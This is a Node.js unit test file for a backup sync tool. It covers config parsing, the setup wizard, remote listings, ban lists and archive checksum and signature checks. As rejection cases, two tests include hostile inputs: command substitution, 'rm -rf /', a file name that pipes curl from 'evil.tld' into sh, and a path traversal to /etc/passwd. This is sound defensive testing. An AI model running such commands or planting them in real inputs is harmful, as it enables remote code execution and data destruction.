'use strict'
// Run with: node --test scripts/beamup-sync/test/unit.test.js
// No root, network or external tools needed.
const test = require('node:test')
const assert = require('node:assert/strict')
const fs = require('node:fs')
const os = require('node:os')
const path = require('node:path')
const { DEFAULTS, parseConf, formatConf, loadConfig, enabledRemotes, wizard } = require('../lib/config')
const { names, latest, isArchive } = require('../lib/remotes')
const { mergeBans, stripBanned } = require('../lib/restore')
const { verifyArchive, sha256 } = require('../lib/backup')

const tmpFile = (name, text) => {
  const file = path.join(fs.mkdtempSync(path.join(os.tmpdir(), 'beamup-sync-test-')), name)
  fs.writeFileSync(file, text)
  return file
}
const load = text => loadConfig({ file: tmpFile('sync.conf', text) })

test('parseConf reads the format written by the old bash wizard', () => {
  const c = parseConf(`# Beamup sync config generated on 2026-01-01
BEAMUP_BASE="/var/backups/beamup"
RETENTION_DAYS="30"
FTP_PASSWORD="p@ss,w0rd#1"
S3_PREFIX=""
export RSYNC_MODE=daemon   # trailing comment
LOCAL_ARCHIVE_DIR="$BEAMUP_BASE/archives"   # reference to an earlier key
DOWNLOAD_DIR="\${BEAMUP_BASE}/downloads"
SINGLE='lit$eral "x"'
ESC="a\\"b\\$c\\\\d"
`)
  assert.deepEqual(c, {
    BEAMUP_BASE: '/var/backups/beamup', RETENTION_DAYS: '30', FTP_PASSWORD: 'p@ss,w0rd#1', S3_PREFIX: '',
    RSYNC_MODE: 'daemon', LOCAL_ARCHIVE_DIR: '/var/backups/beamup/archives', DOWNLOAD_DIR: '/var/backups/beamup/downloads',
    SINGLE: 'lit$eral "x"', ESC: 'a"b$c\\d',
  })
})

test('parseConf never executes anything and rejects what bash would expand', () => {
  assert.throws(() => parseConf('X="$(id)"'), /line 1: command substitution/)
  assert.throws(() => parseConf('A="1"\nX=`id`'), /line 2: command substitution/)
  assert.throws(() => parseConf('rm -rf /'), /expected KEY="value"/)
  assert.throws(() => parseConf('X="Pa$$w0rd"'), /"\$\$" is not supported/)
  assert.throws(() => parseConf('X="abc$Xyz_not_defined_anywhere"'), /unknown variable \$Xyz_not_defined_anywhere/)
  assert.throws(() => parseConf('X="unterminated'), /expected KEY="value"/)
})

test('formatConf round-trips every awkward character through parseConf', () => {
  const tricky = 'p"a\\s$s`w0rd #x \'y\' $HOME $(id)'
  const c = { ...DEFAULTS, FTP_PASSWORD: tricky, S3_SECRET_KEY: '$$', RSYNC_PASSWORD: 'rsync$pw' }
  const back = parseConf(formatConf(c))
  assert.deepEqual(back, c)
})

test('sync.conf.example parses and documents exactly the known keys; only signing differs from the defaults', () => {
  const example = parseConf(fs.readFileSync(path.join(__dirname, '..', 'sync.conf.example'), 'utf8'))
  assert.deepEqual(example, { ...DEFAULTS, BACKUP_SIGNING_ENABLED: 'true' }) // recommended on, off for old configs
})

test('loadConfig: booleans are strict so a typo cannot disable encryption or TLS verification', () => {
  assert.equal(load('BACKUP_ENCRYPTION_ENABLED="yes"\nFTP_VERIFY_TLS="0"').BACKUP_ENCRYPTION_ENABLED, 'true')
  assert.equal(load('FTP_VERIFY_TLS="OFF"').FTP_VERIFY_TLS, 'false')
  assert.equal(load('S3_VERIFY_SSL=""').S3_VERIFY_SSL, 'true') // empty falls back to the default
  assert.throws(() => load('BACKUP_ENCRYPTION_ENABLED="enabled"'), /not a boolean/)
  assert.throws(() => load('RSYNC_MODE="rsyncd"'), /RSYNC_MODE/)
  assert.throws(() => load('ENABLED_REMOTES="ftp,sftp"'), /Unknown remote.*sftp/)
  assert.throws(() => load('RETENTION_DAYS="a week"'), /RETENTION_DAYS/)
})

test('enabledRemotes: ENABLED_REMOTES wins, otherwise the *_ENABLED flags', () => {
  assert.deepEqual(enabledRemotes(load('ENABLED_REMOTES="s3, rsync"\nFTP_ENABLED="true"')), ['s3', 'rsync'])
  assert.deepEqual(enabledRemotes(load('FTP_ENABLED="true"\nRSYNC_ENABLED="true"')), ['ftp', 'rsync'])
  assert.deepEqual(enabledRemotes(load('')), [])
})

test('wizard: Enter keeps values, "-" clears, secrets are kept unless retyped, bad answers are re-asked', () => {
  const start = { ...load('S3_ENABLED="true"\nS3_SECRET_KEY="old-secret"\nS3_ENDPOINT_URL="http://minio:9000"\nS3_BUCKET="b"'), CONFIG_FILE: '/x' }
  const script = {
    'Retention days': ['soon', '7'],            // invalid, then valid
    'Encrypt backups': ['maybe', 'y'],          // invalid, then valid
    'Sign backups': ['y'],
    'S3 endpoint URL': ['-'],                   // clear
    'Enable Rsync remote?': ['y'],
    'Rsync mode': ['daemon'],
    'Rsync host': ['backup.example.com'],
    'Rsync daemon module/path': ['data/backups'],
    'Rsync daemon password': ['pa$$'],
  }
  const asked = []
  const c = wizard(start, question => {
    asked.push(question)
    const key = Object.keys(script).find(k => question.startsWith(k))
    return key && script[key].length ? script[key].shift() : ''
  })
  assert.equal(c.RETENTION_DAYS, '7')
  assert.equal(c.BACKUP_ENCRYPTION_ENABLED, 'true')
  assert.equal(c.BACKUP_SIGNING_ENABLED, 'true')
  assert.ok(asked.some(q => q.startsWith('Sign backups') && q.includes('[n]')), 'an existing config is not switched to signing by default')
  assert.ok(wizard({ ...start, CONFIG_EXISTS: false }, () => '').BACKUP_SIGNING_ENABLED === 'true', 'a new config gets signing suggested')
  assert.equal(c.S3_SECRET_KEY, 'old-secret')
  assert.equal(c.S3_ENDPOINT_URL, '')
  assert.equal(c.S3_BUCKET, 'b')
  assert.deepEqual([c.RSYNC_MODE, c.RSYNC_HOST, c.RSYNC_PORT, c.RSYNC_REMOTE_PATH, c.RSYNC_PASSWORD],
    ['daemon', 'backup.example.com', '873', 'data/backups', 'pa$$'])
  assert.equal(c.ENABLED_REMOTES, 's3,rsync')
  assert.ok(!asked.some(q => q.startsWith('FTP host')), 'questions for a disabled remote are skipped')
  assert.ok(!asked.some(q => q.includes('old-secret')), 'secrets are never echoed in a prompt')
  assert.deepEqual(parseConf(formatConf(c)).RSYNC_PASSWORD, 'pa$$')
})

test('names() parses lftp cls, aws s3 ls and rsync --list-only output', () => {
  const want = ['beamup-backup-20260101_000000.tar.xz', 'beamup-backup-20260102_000000.tar.xz.age']
  assert.deepEqual(names('backups/beamup-backup-20260102_000000.tar.xz.age\r\nbackups/beamup-backup-20260101_000000.tar.xz\nnotes.txt\n'), want)
  assert.deepEqual(names(`                           PRE old/
2026-01-01 00:00:00       1234 beamup-backup-20260101_000000.tar.xz
2026-01-01 00:00:00         99 beamup-backup-20260101_000000.tar.xz.sha256
2026-01-02 00:00:00       1234 beamup-backup-20260102_000000.tar.xz.age`), want)
  assert.deepEqual(names(`drwxr-xr-x          4,096 2026/01/02 00:00:00 .
-rw-r--r--          1,234 2026/01/02 00:00:00 beamup-backup-20260102_000000.tar.xz.age
-rw-r--r--          1,234 2026/01/01 00:00:00 beamup-backup-20260101_000000.tar.xz`), want)
})

test('hostile remote file names are ignored, not passed on', () => {
  assert.deepEqual(names('zz;!curl evil.tld|sh;.tar.xz\n$(id).tar.xz\n-rf.tar.xz\n..tar.xz\nok-1.tar.xz\n'), ['ok-1.tar.xz'])
  assert.equal(isArchive('../../etc/passwd.tar.xz'), false)
  assert.equal(isArchive('a b.tar.xz'), false)
})

test('latest() only considers timestamped names, so a custom name can never shadow newer backups', () => {
  assert.equal(latest([
    'beamup-backup-20261101_000000.tar.xz', 'beamup-backup-pre-migration.tar.xz', 'zzz.tar.xz',
    'beamup-backup-20261118_000000.tar.xz.age',
  ]), 'beamup-backup-20261118_000000.tar.xz.age')
  assert.equal(latest(['custom.tar.xz']), undefined)
})

test('ban list: restore merges, never un-bans', () => {
  assert.deepEqual(mergeBans(['bbb', 'ccc'], ['aaa', 'bbb']), ['bbb', 'ccc', 'aaa'])
  assert.deepEqual(mergeBans([], []), [])
})

test('ban list: banned users are dropped from a restored authorized_keys', () => {
  const keys = [
    'command="beamup-entry $SSH_ORIGINAL_COMMAND",restrict ssh-rsa AAAA Control Key',
    `command="GITHUB_USER='aaaaaaaaaaaa' beamup-entry $SSH_ORIGINAL_COMMAND",restrict ssh-ed25519 AAAAuserA`,
    `command="GITHUB_USER='bbbbbbbbbbbb' beamup-entry $SSH_ORIGINAL_COMMAND",restrict ssh-ed25519 AAAAuserB1`,
    `command="GITHUB_USER='bbbbbbbbbbbb' beamup-entry $SSH_ORIGINAL_COMMAND",restrict ssh-rsa AAAAuserB2`,
  ]
  const r = stripBanned(`${keys.join('\n')}\n`, ['bbbbbbbbbbbb', 'cccccccccccc'])
  assert.equal(r.removed, 2)
  assert.equal(r.text, `${keys[0]}\n${keys[1]}\n`)
  assert.deepEqual(stripBanned(`${keys[0]}\n`, []), { text: `${keys[0]}\n`, removed: 0 })
})

test('verifyArchive checks the archive itself, whatever file name the .sha256 mentions', () => {
  const unsigned = load('')
  const file = tmpFile('a.tar.xz', 'archive bytes')
  fs.writeFileSync(`${file}.sha256`, `${sha256(file)}  a.tar.xz\n`)
  verifyArchive(unsigned, file)
  // A checksum file that is valid for some other file must not pass.
  const other = tmpFile('other', 'something else')
  fs.writeFileSync(`${file}.sha256`, `${sha256(other)}  ${other}\n`)
  assert.throws(() => verifyArchive(unsigned, file), /Checksum mismatch/)
  fs.rmSync(`${file}.sha256`)
  assert.throws(() => verifyArchive(unsigned, file), /Checksum not found/)
})

test('verifyArchive: with signing on, an archive without a signature is refused unless explicitly allowed', () => {
  const signing = load('BACKUP_SIGNING_ENABLED="true"')
  const file = tmpFile('a.tar.xz', 'archive bytes')
  fs.writeFileSync(`${file}.sha256`, `${sha256(file)}  a.tar.xz\n`)
  assert.throws(() => verifyArchive(signing, file), /Signature not found/)
  verifyArchive(signing, file, { allowUnsigned: true })
})
